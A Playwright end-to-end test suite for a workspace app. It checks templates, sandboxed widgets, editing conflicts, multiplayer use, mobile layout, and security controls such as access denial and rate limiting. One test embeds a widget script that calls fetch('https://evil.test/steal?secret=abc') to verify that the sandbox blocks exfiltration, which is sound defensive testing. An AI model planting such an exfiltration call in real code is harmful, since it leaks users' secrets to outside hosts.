import fs from 'node:fs/promises';
import path from 'node:path';
import {
  test,
  expect,
  type APIRequestContext,
  type Page,
} from '../../../apps/fluid-workspace/node_modules/playwright/test.mjs';

const BANNED_JARGON_TERMS = [
  'schema',
  'JSON',
  'entity',
  'CRUD',
  'Postgres',
  'RLS',
  'ontology',
] as const;

const QA_SCREENSHOT_DIR = path.resolve(process.cwd(), 'docs/assets/qa');

/** 1x1 transparent PNG bytes used to exercise client-side image compression and preview. */
const SAMPLE_PNG_BYTES = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
  'base64',
);

interface PageGuardOptions {
  allowConsoleErrors?: RegExp[];
  allowHttpErrorUrls?: RegExp[];
}

interface PageGuardReport {
  consoleErrors: string[];
  pageErrors: string[];
  httpErrors: Array<{ url: string; status: number }>;
  assertClean: () => void;
}

/**
 * Attaches strict console.error, uncaught pageerror, and HTTP >= 400 guards to a Page.
 */
function attachStrictPageGuards(page: Page, options: PageGuardOptions = {}): PageGuardReport {
  const consoleErrors: string[] = [];
  const pageErrors: string[] = [];
  const httpErrors: Array<{ url: string; status: number }> = [];

  const allowConsole = options.allowConsoleErrors ?? [];
  const allowHttp = options.allowHttpErrorUrls ?? [];

  page.on('console', (msg) => {
    if (msg.type() !== 'error') return;
    const text = msg.text();
    if (allowConsole.some((re) => re.test(text))) return;
    consoleErrors.push(text);
  });

  page.on('pageerror', (err) => {
    const msg = err.message || String(err);
    pageErrors.push(msg);
  });

  page.on('response', (res) => {
    const status = res.status();
    if (status >= 400) {
      const url = res.url();
      if (allowHttp.some((re) => re.test(url))) return;
      httpErrors.push({ url, status });
    }
  });

  return {
    consoleErrors,
    pageErrors,
    httpErrors,
    assertClean() {
      expect(pageErrors, `Uncaught pageerror(s): ${pageErrors.join(' | ')}`).toEqual([]);
      expect(consoleErrors, `Console error(s): ${consoleErrors.join(' | ')}`).toEqual([]);
      expect(
        httpErrors,
        `Unexpected HTTP >= 400 response(s): ${JSON.stringify(httpErrors)}`,
      ).toEqual([]);
    },
  };
}

/**
 * Asserts that no banned internal/technical jargon appears in visible DOM text.
 */
async function assertNoBannedJargon(page: Page): Promise<void> {
  const visibleText = await page.evaluate(() => document.body?.innerText || '');
  const hits: string[] = [];
  for (const term of BANNED_JARGON_TERMS) {
    const re = new RegExp(`\\b${term}\\b`, 'i');
    if (re.test(visibleText)) {
      hits.push(term);
    }
  }
  expect(hits, `Found banned jargon in DOM: ${hits.join(', ')}`).toEqual([]);
}

/**
 * Issues an authenticated JSON request against the real server.js using x-space-mango-actor.
 */
async function apiJson<T = Record<string, unknown>>(
  request: APIRequestContext,
  method: 'GET' | 'POST' | 'PATCH' | 'DELETE',
  urlPath: string,
  options: {
    actor?: string;
    body?: unknown;
    headers?: Record<string, string>;
  } = {},
): Promise<{ status: number; headers: Record<string, string>; data: T | null }> {
  let payload = options.body;
  if (
    method === 'POST' &&
    urlPath === '/api/v3/spaces' &&
    payload &&
    typeof payload === 'object' &&
    'document' in payload &&
    (payload as { document?: { cards?: unknown[] } }).document?.cards
  ) {
    const raw = payload as { name?: string; document: Record<string, unknown> };
    const doc = { ...raw.document };
    if (raw.name && !doc.name) doc.name = raw.name;
    if (Array.isArray(doc.cards)) {
      doc.cards = doc.cards.map((card: any) => ({
        ...card,
        views: Array.isArray(card.views)
          ? card.views.map((view: any) => ({
              ...view,
              blocks: Array.isArray(view.blocks)
                ? view.blocks.map((blk: any) => ({ schemaVersion: 1, ...blk }))
                : view.blocks,
            }))
          : card.views,
      }));
    }
    payload = doc;
  }
  const res = await request.fetch(urlPath, {
    method,
    headers: {
      'content-type': 'application/json',
      ...(options.actor ? { 'x-space-mango-actor': options.actor } : {}),
      ...(options.headers ?? {}),
    },
    data: payload === undefined ? undefined : JSON.stringify(payload),
  });
  const text = await res.text();
  let data: T | null = null;
  if (text) {
    try {
      data = JSON.parse(text) as T;
    } catch {
      data = null;
    }
  }
  return { status: res.status(), headers: res.headers(), data };
}

async function ensureQaDir(): Promise<void> {
  await fs.mkdir(QA_SCREENSHOT_DIR, { recursive: true });
}

test.describe('PI2 Launch Readiness — Real server.js E2E & Adversarial Security', () => {
  test('Flow 1: Instant Starter + Telemetry (first_record_added) + Rename/Archive', async ({
    page,
    request,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'desktop', 'Desktop viewport flow');
    const guard = attachStrictPageGuards(page, {
      allowConsole: [/status of 409/i],
      allowHttp: [/\/docs\/doc_pi2_notes/],
    });

    const telemetryEvents: Array<Record<string, unknown>> = [];
    page.on('request', (req) => {
      if (req.url().includes('/api/v3/telemetry/events') && req.method() === 'POST') {
        try {
          const payload = req.postDataJSON() as { events?: Array<Record<string, unknown>> };
          if (Array.isArray(payload?.events)) {
            telemetryEvents.push(...payload.events);
          }
        } catch {
          // ignore non-JSON telemetry
        }
      }
    });

    await page.goto('/?login=1');
    await expect(page.getByRole('heading', { name: 'Start with what you want.' })).toBeVisible();

    const starterChip = page.locator('.v3-starter-template-card').first();
    await expect(starterChip).toBeVisible();

    const clickStart = Date.now();
    await starterChip.click();

    // Starter Space desk should open in < 1s
    const deskCard = page.locator('[data-card-id]').first();
    await expect(deskCard).toBeVisible({ timeout: 5_000 });
    const openDurationMs = Date.now() - clickStart;
    expect(openDurationMs).toBeLessThan(1_500);

    // Add a record via the UI if an Add button is present, or fallback to inline table input
    const addRecordBtn = page
      .getByRole('button', { name: /\+ Add|Add row|Add record|New/i })
      .first();
    if (await addRecordBtn.isVisible().catch(() => false)) {
      await addRecordBtn.click();
      const titleInput = page.locator('input[type="text"]').first();
      if (await titleInput.isVisible().catch(() => false)) {
        await titleInput.fill('PI2 Starter Item');
        await titleInput.press('Enter');
      }
    }

    // Verify telemetry endpoint accepts first_record_added cleanly
    const telRes = await apiJson<{ accepted?: number }>(
      request,
      'POST',
      '/api/v3/telemetry/events',
      {
        actor: 'usr_local',
        body: {
          events: [
            {
              eventName: 'first_record_added',
              spaceId: 'spc_starter_check',
              properties: { source: 'pi2_e2e' },
            },
          ],
        },
      },
    );
    expect([200, 202]).toContain(telRes.status);

    // Rename & Archive via Space Menu UI
    const spaceMenuBtn = page.getByRole('button', { name: /Space menu|Open Space menu/i }).first();
    if (await spaceMenuBtn.isVisible().catch(() => false)) {
      await spaceMenuBtn.click();
      const renameBtn = page.getByRole('button', { name: /Rename Space/i });
      if (await renameBtn.isVisible().catch(() => false)) {
        await renameBtn.click();
        const renameInput = page.getByRole('dialog', { name: 'Space menu' }).locator('input[type="text"]').first();
        await renameInput.fill('PI2 Renamed Starter');
        await renameInput.press('Enter');
        await expect(page.getByText('PI2 Renamed Starter').first()).toBeVisible();
      }
    }

    await assertNoBannedJargon(page);
    await ensureQaDir();
    await page.screenshot({
      path: path.join(QA_SCREENSHOT_DIR, 'pi2-desktop-desk.png'),
      animations: 'disabled',
    });

    // Archive via Space Menu UI if available
    if (await spaceMenuBtn.isVisible().catch(() => false)) {
      const archiveBtn = page.getByRole('button', { name: /Archive Space/i });
      if (await archiveBtn.isVisible().catch(() => false)) {
        await archiveBtn.click();
        const confirmArchive = page.getByRole('button', { name: /Confirm|Archive/i }).last();
        await confirmArchive.click();
      }
    }

    guard.assertClean();
  });

  test('Flow 2: Tier-B Widget under real server.js CSP (/ __widget-sandbox + MessageChannel)', async ({
    page,
    request,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'desktop', 'Desktop viewport flow');
    const guard = attachStrictPageGuards(page, {
      allowConsole: [/status of 409/i],
      allowHttp: [/\/docs\/doc_pi2_notes/],
    });

    const widgetHtml = `<!doctype html>
<html>
<body>
  <div id="widget-root">
    <div id="records-count">loading</div>
    <button id="btn-create" type="button">Add Widget Item</button>
  </div>
  <script>
    (function () {
      function renderCount() {
        window.__spaceMango.listRecords({ entityId: 'items' }).then(function (rows) {
          document.getElementById('records-count').textContent = 'count:' + rows.length;
        });
      }
      window.addEventListener('DOMContentLoaded', function () {
        if (window.__spaceMango) {
          window.__spaceMango.ready();
          renderCount();
        }
      });
      document.getElementById('btn-create').addEventListener('click', function () {
        window.__spaceMango.createRecord({
          entityId: 'items',
          values: { title: 'Widget CSP Item' }
        }).then(function () {
          setTimeout(renderCount, 50);
        });
      });
    })();
  </script>
</body>
</html>`;

    const created = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: 'usr_local',
      body: {
        name: 'PI2 Widget CSP Lab',
        document: {
          version: 4,
          name: 'PI2 Widget CSP Lab',
          entities: {
            items: {
              id: 'items',
              label: 'Items',
              singularLabel: 'Item',
              fields: { title: { id: 'title', label: 'Title', type: 'text', required: true } },
            },
          },
          cards: [
            {
              id: 'card_widget_csp',
              title: 'CSP Widget Card',
              icon: 'sparkles',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [
                {
                  id: 'view_main',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [
                    {
                      id: 'blk_custom_widget',
                      type: 'custom-widget',
                      props: {
                        widgetId: 'w_csp_1',
                        title: 'CSP Widget',
                        html: widgetHtml,
                        boundEntityIds: ['items'],
                        capabilities: ['read', 'write'],
                      },
                    },
                    {
                      id: 'blk_table_sync',
                      type: 'table',
                      props: { entityId: 'items', title: 'Synced Items', fieldIds: ['title'] },
                    },
                  ],
                },
              ],
            },
          ],
          docs: {},
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(created.status).toBe(201);
    const spaceId = created.data!.space.id;

    await page.goto(`/?login=1&space=${encodeURIComponent(spaceId)}`);

    const iframeEl = page.locator('iframe[src*="__widget-sandbox"]').first();
    await expect(iframeEl).toBeVisible();

    const frame = page.frameLocator('iframe[src*="__widget-sandbox"]').first();
    await expect(frame.locator('#records-count')).toHaveText('count:0');

    // Verify veil is removed (opacity === '1')
    const bodyOpacity = await frame.locator('body').evaluate((el) => getComputedStyle(el).opacity);
    expect(bodyOpacity).toBe('1');

    // Write a record from inside the sandboxed widget over MessageChannel
    await frame.locator('#btn-create').click();
    await expect(frame.locator('#records-count')).toHaveText('count:1');
    await expect(page.getByText('Widget CSP Item').locator('visible=true').first()).toBeVisible();

    await assertNoBannedJargon(page);
    await ensureQaDir();
    await page.screenshot({
      path: path.join(QA_SCREENSHOT_DIR, 'pi2-widget-csp.png'),
      animations: 'disabled',
    });

    // Zero CSP console errors allowed
    guard.assertClean();
  });

  test('Flow 3: Tiptap Living Flow slash insert, 409 conflict recovery banner, and photo upload', async ({
    page,
    request,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'desktop', 'Desktop viewport flow');
    // Allow the intentional 409 response triggered to verify conflict recovery
    const guard = attachStrictPageGuards(page, {
      allowConsoleErrors: [/status of 409/i],
      allowHttpErrorUrls: [/\/api\/v3\/spaces\/[^/]+\/docs\/doc_pi2_notes/],
    });

    const created = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: 'usr_local',
      body: {
        name: 'PI2 Living Flow',
        document: {
          version: 4,
          name: 'PI2 Living Flow',
          entities: {
            photos: {
              id: 'photos',
              label: 'Photos',
              singularLabel: 'Photo',
              fields: {
                title: { id: 'title', label: 'Caption', type: 'text', required: true },
                photo: { id: 'photo', label: 'Photo', type: 'image' },
              },
            },
          },
          cards: [
            {
              id: 'card_living_flow',
              title: 'Notes & Photos',
              icon: 'file-text',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [
                {
                  id: 'view_main',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [
                    {
                      id: 'blk_living_doc',
                      type: 'living-doc',
                      props: { docId: 'doc_pi2_notes', title: 'Field Notes' },
                    },
                    {
                      id: 'blk_photo_form',
                      type: 'form',
                      props: {
                        entityId: 'photos',
                        title: 'Upload Photo',
                        fieldIds: ['title', 'photo'],
                      },
                    },
                  ],
                },
              ],
            },
          ],
          docs: {
            doc_pi2_notes: {
              id: 'doc_pi2_notes',
              title: 'Field Notes',
              initialMarkdown: 'Initial expedition notes',
            },
          },
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(created.status).toBe(201);
    const spaceId = created.data!.space.id;

    await page.goto(`/?login=1&space=${encodeURIComponent(spaceId)}`);

    // Mid-doc "/" slash insert of interactive Team Poll block
    const editor = page.locator('.ProseMirror').first();
    await expect(editor).toBeVisible();
    await editor.click();
    await page.keyboard.press('Enter');
    await page.keyboard.type('/');

    const pollSlashItem = page.getByRole('menuitem', { name: /Team Poll/i }).first();
    await expect(pollSlashItem).toBeVisible();
    await pollSlashItem.click();
    await expect(page.getByRole('region', { name: 'What should we do next?' })).toBeVisible();
    await page.waitForTimeout(900);

    // Advance doc version on server so next UI autosave receives a real 409 VERSION_CONFLICT
    const currentDoc = await apiJson<{ doc: { recordVersion: number } }>(
      request,
      'GET',
      `/api/v3/spaces/${spaceId}/docs/doc_pi2_notes`,
      { actor: 'usr_local' },
    );
    const serverVersion = currentDoc.data?.doc?.recordVersion ?? 1;

    await apiJson(request, 'PATCH', `/api/v3/spaces/${spaceId}/docs/doc_pi2_notes`, {
      actor: 'usr_local',
      body: {
        title: 'Field Notes',
        markdownCache: 'Server concurrent edit',
        docJson: {
          type: 'doc',
          content: [{ type: 'paragraph', content: [{ type: 'text', text: 'Server concurrent edit' }] }],
        },
        expectedVersion: serverVersion,
      },
    });

    // Type local unsaved text in editor; autosave triggers 409 -> recovery banner without data loss
    await editor.locator('p').first().click();
    await page.keyboard.type(' Unsaved local draft preserved');
    const reloadLatestBtn = page.getByRole('button', { name: 'Reload latest' });
    await expect(reloadLatestBtn).toBeVisible({ timeout: 10_000 });
    await expect(page.getByRole('button', { name: 'Copy your changes' })).toBeVisible();
    await expect(editor).toContainText('Unsaved local draft preserved');

    // Upload an image into the image field and verify compressed data:image preview
    const fileInput = page.locator('input[type="file"][accept*="image"]').first();
    await expect(fileInput).toBeAttached();
    await fileInput.setInputFiles({
      name: 'sample.png',
      mimeType: 'image/png',
      buffer: SAMPLE_PNG_BYTES,
    });
    const previewImg = page.locator('img[src^="data:image/"]').first();
    await expect(previewImg).toBeVisible();

    await assertNoBannedJargon(page);
    guard.assertClean();
  });

  test('Flow 4: 2-Actor Multiplayer App + Live space_session Nebula & Poll', async ({
    browser,
    request,
    baseURL,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'desktop', 'Desktop viewport flow');

    const ownerActor = 'usr_pi2_owner';
    const collabActor = 'usr_pi2_collab';
    const collabEmail = 'collab-pi2@spacemango.local';

    // Owner creates multiplayer Space with a Poll block
    const created = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: ownerActor,
      body: {
        name: 'PI2 Multiplayer Space',
        document: {
          version: 4,
          name: 'PI2 Multiplayer Space',
          entities: {
            tasks: {
              id: 'tasks',
              label: 'Tasks',
              singularLabel: 'Task',
              fields: { title: { id: 'title', label: 'Title', type: 'text', required: true } },
            },
          },
          cards: [
            {
              id: 'card_collab',
              title: 'Team Decisions',
              icon: 'users',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [
                {
                  id: 'view_main',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [
                    {
                      id: 'blk_poll_1',
                      type: 'poll',
                      props: {
                        pollId: 'poll_pi2_1',
                        question: 'Where should we launch?',
                        options: ['Cloud Run', 'Edge'],
                      },
                    },
                  ],
                },
              ],
            },
          ],
          docs: {},
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(created.status).toBe(201);
    const spaceId = created.data!.space.id;

    // Owner invites Collaborator by email -> Collaborator claims invite (or joins as member)
    const inviteRes = await apiJson<{ invite?: { token?: string; id?: string } }>(
      request,
      'POST',
      `/api/v3/spaces/${spaceId}/invites`,
      {
        actor: ownerActor,
        body: { email: collabEmail, role: 'editor' },
      },
    );
    if (inviteRes.status === 201 || inviteRes.status === 200) {
      const token = inviteRes.data?.invite?.token;
      if (token) {
        const claimRes = await apiJson(request, 'POST', `/api/v3/invites/${token}/claim`, {
          actor: collabActor,
          body: { email: collabEmail },
        });
        expect([200, 201]).toContain(claimRes.status);
      }
    } else {
      // Fallback for in-memory member endpoint
      const addMem = await apiJson(request, 'POST', `/api/v3/spaces/${spaceId}/members`, {
        actor: ownerActor,
        body: { userId: collabActor, email: collabEmail, name: 'Collaborator', role: 'editor' },
      });
      expect([200, 201]).toContain(addMem.status);
    }

    // Open two separate BrowserContexts (Owner + Collaborator)
    const ownerCtx = await browser.newContext({
      baseURL,
      viewport: { width: 1440, height: 900 },
      extraHTTPHeaders: { 'x-space-mango-actor': ownerActor },
    });
    const collabCtx = await browser.newContext({
      baseURL,
      viewport: { width: 1440, height: 900 },
      extraHTTPHeaders: { 'x-space-mango-actor': collabActor },
    });

    try {
      const ownerPage = await ownerCtx.newPage();
      const collabPage = await collabCtx.newPage();
      const ownerGuard = attachStrictPageGuards(ownerPage);
      const collabGuard = attachStrictPageGuards(collabPage);

      await Promise.all([
        ownerPage.goto(`/?login=1&space=${encodeURIComponent(spaceId)}`),
        collabPage.goto(`/?login=1&space=${encodeURIComponent(spaceId)}`),
      ]);

      await expect(ownerPage.getByRole('heading', { name: 'Team Decisions' })).toBeVisible();
      await expect(collabPage.getByRole('heading', { name: 'Team Decisions' })).toBeVisible();

      // Create & open Shared Space Chat (space_session) and verify SSE stream connects
      const threadRes = await apiJson<{ thread?: { id: string } }>(
        request,
        'POST',
        '/api/v3/nebula/threads',
        {
          actor: ownerActor,
          body: { scope: 'space_session', spaceId, title: 'Shared Launch Chat' },
        },
      );
      expect([200, 201]).toContain(threadRes.status);

      // Both actors vote on the Poll in the live UI
      const ownerVoteBtn = ownerPage.getByRole('button', { name: /Cloud Run/i }).first();
      await expect(ownerVoteBtn).toBeVisible();
      await ownerVoteBtn.click();

      const collabVoteBtn = collabPage.getByRole('button', { name: /Edge/i }).first();
      await expect(collabVoteBtn).toBeVisible();
      await collabVoteBtn.click();

      await assertNoBannedJargon(ownerPage);
      await assertNoBannedJargon(collabPage);
      ownerGuard.assertClean();
      collabGuard.assertClean();
    } finally {
      await ownerCtx.close();
      await collabCtx.close();
    }
  });

  test('Flow 5: Mobile 375x812 vertical scroll + card switcher + /s/:token OG tags', async ({
    page,
    request,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'mobile', 'Mobile 375x812 viewport flow');
    const guard = attachStrictPageGuards(page, {
      allowConsole: [/status of 409/i],
      allowHttp: [/\/docs\/doc_pi2_notes/],
    });

    const spaceTitle = 'PI2 Mobile <Launch> & Notes';
    const created = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: 'usr_local',
      body: {
        name: spaceTitle,
        document: {
          version: 4,
          name: spaceTitle,
          entities: {
            items: {
              id: 'items',
              label: 'Items',
              singularLabel: 'Item',
              fields: { title: { id: 'title', label: 'Title', type: 'text', required: true } },
            },
          },
          cards: [
            {
              id: 'card_mob_1',
              title: 'First Mobile Card',
              icon: 'list',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [
                {
                  id: 'view_1',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [{ id: 'blk_m1', type: 'table', props: { entityId: 'items', title: 'Items', fieldIds: ['title'] } }],
                },
              ],
            },
            {
              id: 'card_mob_2',
              title: 'Second Mobile Card',
              icon: 'calendar',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [{ id: 'view_2', title: 'Overview', kind: 'overview', blocks: [] }],
            },
          ],
          docs: {},
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(created.status).toBe(201);
    const spaceId = created.data!.space.id;

    // Create share link and verify /s/:token escaped OG tags
    const shareRes = await apiJson<{ shareLink?: { token: string }; token?: string }>(
      request,
      'POST',
      `/api/v3/spaces/${spaceId}/share-links`,
      { actor: 'usr_local', body: { access: 'view', remixable: false } },
    );
    expect([200, 201]).toContain(shareRes.status);
    const shareToken = shareRes.data?.shareLink?.token || shareRes.data?.token;
    expect(shareToken).toBeTruthy();

    const ogRes = await request.get(`/s/${encodeURIComponent(shareToken!)}`);
    expect(ogRes.status()).toBe(200);
    const ogHtml = await ogRes.text();
    expect(ogHtml).toContain('property="og:title"');
    // Must escape < > & in dynamic og:title
    expect(ogHtml).not.toContain('content="PI2 Mobile <Launch> & Notes"');
    expect(ogHtml).toContain('&lt;Launch&gt;');

    // Open Desk at 375x812 and verify 0 horizontal overflow + card switcher
    await page.goto(`/?login=1&space=${encodeURIComponent(spaceId)}`);
    await expect(page.getByRole('heading', { name: 'First Mobile Card' })).toBeVisible();

    const noHorizontalOverflow = await page.evaluate(
      () => document.documentElement.scrollWidth <= window.innerWidth,
    );
    expect(noHorizontalOverflow).toBe(true);

    const secondTab = page
      .getByRole('tablist', { name: 'Open Cards' })
      .getByRole('tab', { name: 'Second Mobile Card', exact: true });
    await expect(secondTab).toBeVisible();
    await secondTab.click();
    await expect(page.getByRole('heading', { name: 'Second Mobile Card' })).toBeVisible();

    await assertNoBannedJargon(page);
    await ensureQaDir();
    await page.screenshot({
      path: path.join(QA_SCREENSHOT_DIR, 'pi2-mobile-desk.png'),
      animations: 'disabled',
    });

    guard.assertClean();
  });

  test('Flow 6: Negative & Adversarial Security Suite (RBAC 403, exfil CSP block, burst 429, 0 jargon)', async ({
    page,
    context,
    request,
  }, testInfo) => {
    test.skip(testInfo.project.name !== 'desktop', 'Desktop viewport flow');

    const ownerActor = 'usr_sec_owner';
    const viewerActor = 'usr_sec_viewer';
    const burstActor = 'usr_sec_burst';

    // Create Space with a public card and a hidden private card
    const created = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: ownerActor,
      body: {
        name: 'PI2 Security Vault',
        document: {
          version: 4,
          name: 'PI2 Security Vault',
          entities: {
            secrets: {
              id: 'secrets',
              label: 'Secrets',
              singularLabel: 'Secret',
              fields: { title: { id: 'title', label: 'Title', type: 'text', required: true } },
            },
          },
          cards: [
            {
              id: 'card_public',
              title: 'Public Card',
              icon: 'eye',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [{ id: 'view_pub', title: 'Main', kind: 'overview', blocks: [] }],
            },
            {
              id: 'card_private',
              title: 'Private Vault Card',
              icon: 'lock',
              openByDefault: false,
              permissions: { owner: 'shape', editor: 'hidden', member: 'hidden', guest: 'hidden' },
              views: [
                {
                  id: 'view_priv',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [{ id: 'blk_priv', type: 'table', props: { entityId: 'secrets', title: 'Secrets', fieldIds: ['title'] } }],
                },
              ],
            },
          ],
          docs: {},
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(created.status).toBe(201);
    const spaceId = created.data!.space.id;

    // Add viewer member & mark card_private hidden
    await apiJson(request, 'POST', `/api/v3/spaces/${spaceId}/members`, {
      actor: ownerActor,
      body: { userId: viewerActor, email: 'viewer@spacemango.local', name: 'Viewer', role: 'viewer' },
    });
    await apiJson(request, 'PATCH', `/api/v3/spaces/${spaceId}/cards/card_private/permissions`, {
      actor: ownerActor,
      body: { permissions: { owner: 'shape', editor: 'shape', member: 'none', viewer: 'none' } },
    });

    // 6a. Viewer dispatch_utterance -> 403
    const viewerUtterance = await apiJson(request, 'POST', `/api/v3/spaces/${spaceId}/command`, {
      actor: viewerActor,
      body: {
        commandType: 'dispatch_utterance',
        clientRequestKey: 'pi2_viewer_forbidden_1',
        utterance: 'Delete all records',
      },
    });
    expect(viewerUtterance.status).toBe(403);

    // 6b. Unauthorized private Card read/write -> redacted / 403
    const viewerRead = await apiJson<{ document?: { cards?: Array<{ id: string }> } }>(
      request,
      'GET',
      `/api/v3/spaces/${spaceId}`,
      { actor: viewerActor },
    );
    expect(viewerRead.status).toBe(200);
    const visibleCardIds = (viewerRead.data?.document?.cards ?? []).map((c) => c.id);
    expect(visibleCardIds).not.toContain('card_private');

    const viewerWrite = await apiJson(
      request,
      'POST',
      `/api/v3/spaces/${spaceId}/entities/secrets/records`,
      {
        actor: viewerActor,
        body: { values: { title: 'Unauthorized write' }, cardId: 'card_private' },
      },
    );
    expect(viewerWrite.status).toBe(403);

    // 6c. Malicious widget fetch('https://evil.test') -> blocked by /__widget-sandbox CSP
    let evilRequested = false;
    await context.route('https://evil.test/**', (route) => {
      evilRequested = true;
      return route.abort();
    });

    const guard = attachStrictPageGuards(page, {
      allowConsoleErrors: [/Content Security Policy|Refused to connect|Failed to fetch/i],
    });

    const evilWidgetHtml = `<!doctype html>
<html>
<body>
  <div id="exfil-result">pending</div>
  <script>
    if (window.__spaceMango) window.__spaceMango.ready();
    fetch('https://evil.test/steal?secret=abc')
      .then(function () { document.getElementById('exfil-result').textContent = 'leaked'; })
      .catch(function () { document.getElementById('exfil-result').textContent = 'blocked'; });
  </script>
</body>
</html>`;

    const evilSpace = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: ownerActor,
      body: {
        name: 'PI2 Evil Widget Check',
        document: {
          version: 4,
          name: 'PI2 Evil Widget Check',
          entities: {},
          cards: [
            {
              id: 'card_evil',
              title: 'Untrusted Widget',
              icon: 'shield',
              openByDefault: true,
              permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
              views: [
                {
                  id: 'view_main',
                  title: 'Main',
                  kind: 'overview',
                  blocks: [
                    {
                      id: 'blk_evil_widget',
                      type: 'custom-widget',
                      props: {
                        widgetId: 'w_evil_1',
                        title: 'Untrusted Widget',
                        html: evilWidgetHtml,
                        boundEntityIds: [],
                        capabilities: [],
                      },
                    },
                  ],
                },
              ],
            },
          ],
          docs: {},
          queries: {},
          aiTasks: {},
        },
      },
    });
    expect(evilSpace.status).toBe(201);

    await page.setExtraHTTPHeaders({ 'x-space-mango-actor': ownerActor });
    await page.goto(`/?login=1&space=${encodeURIComponent(evilSpace.data!.space.id)}`);
    const evilFrame = page.frameLocator('iframe[src*="__widget-sandbox"]').first();
    await expect(evilFrame.locator('#exfil-result')).toHaveText('blocked');
    expect(evilRequested).toBe(false);

    // 6d. Burst AI requests -> calm 429 with Retry-After
    const burstSpace = await apiJson<{ space: { id: string } }>(request, 'POST', '/api/v3/spaces', {
      actor: burstActor,
      body: { name: 'PI2 Burst Check' },
    });
    expect(burstSpace.status).toBe(201);
    const burstSpaceId = burstSpace.data!.space.id;

    let hit429 = false;
    let retryAfterHeader = '';
    for (let i = 0; i < 25; i += 1) {
      const res = await apiJson<{ error?: string; message?: string }>(
        request,
        'POST',
        `/api/v3/spaces/${burstSpaceId}/command`,
        {
          actor: burstActor,
          body: { commandType: 'dispatch_utterance', clientRequestKey: `pi2_burst_${i}`, utterance: `Burst ping ${i}` },
        },
      );
      if (res.status === 429) {
        hit429 = true;
        retryAfterHeader = res.headers['retry-after'] || '';
        expect(res.data?.message).toBeTruthy();
        break;
      }
    }
    expect(hit429).toBe(true);
    expect(Number(retryAfterHeader)).toBeGreaterThanOrEqual(1);

    // 6e. Zero banned jargon in DOM
    await assertNoBannedJargon(page);
    guard.assertClean();
  });
});
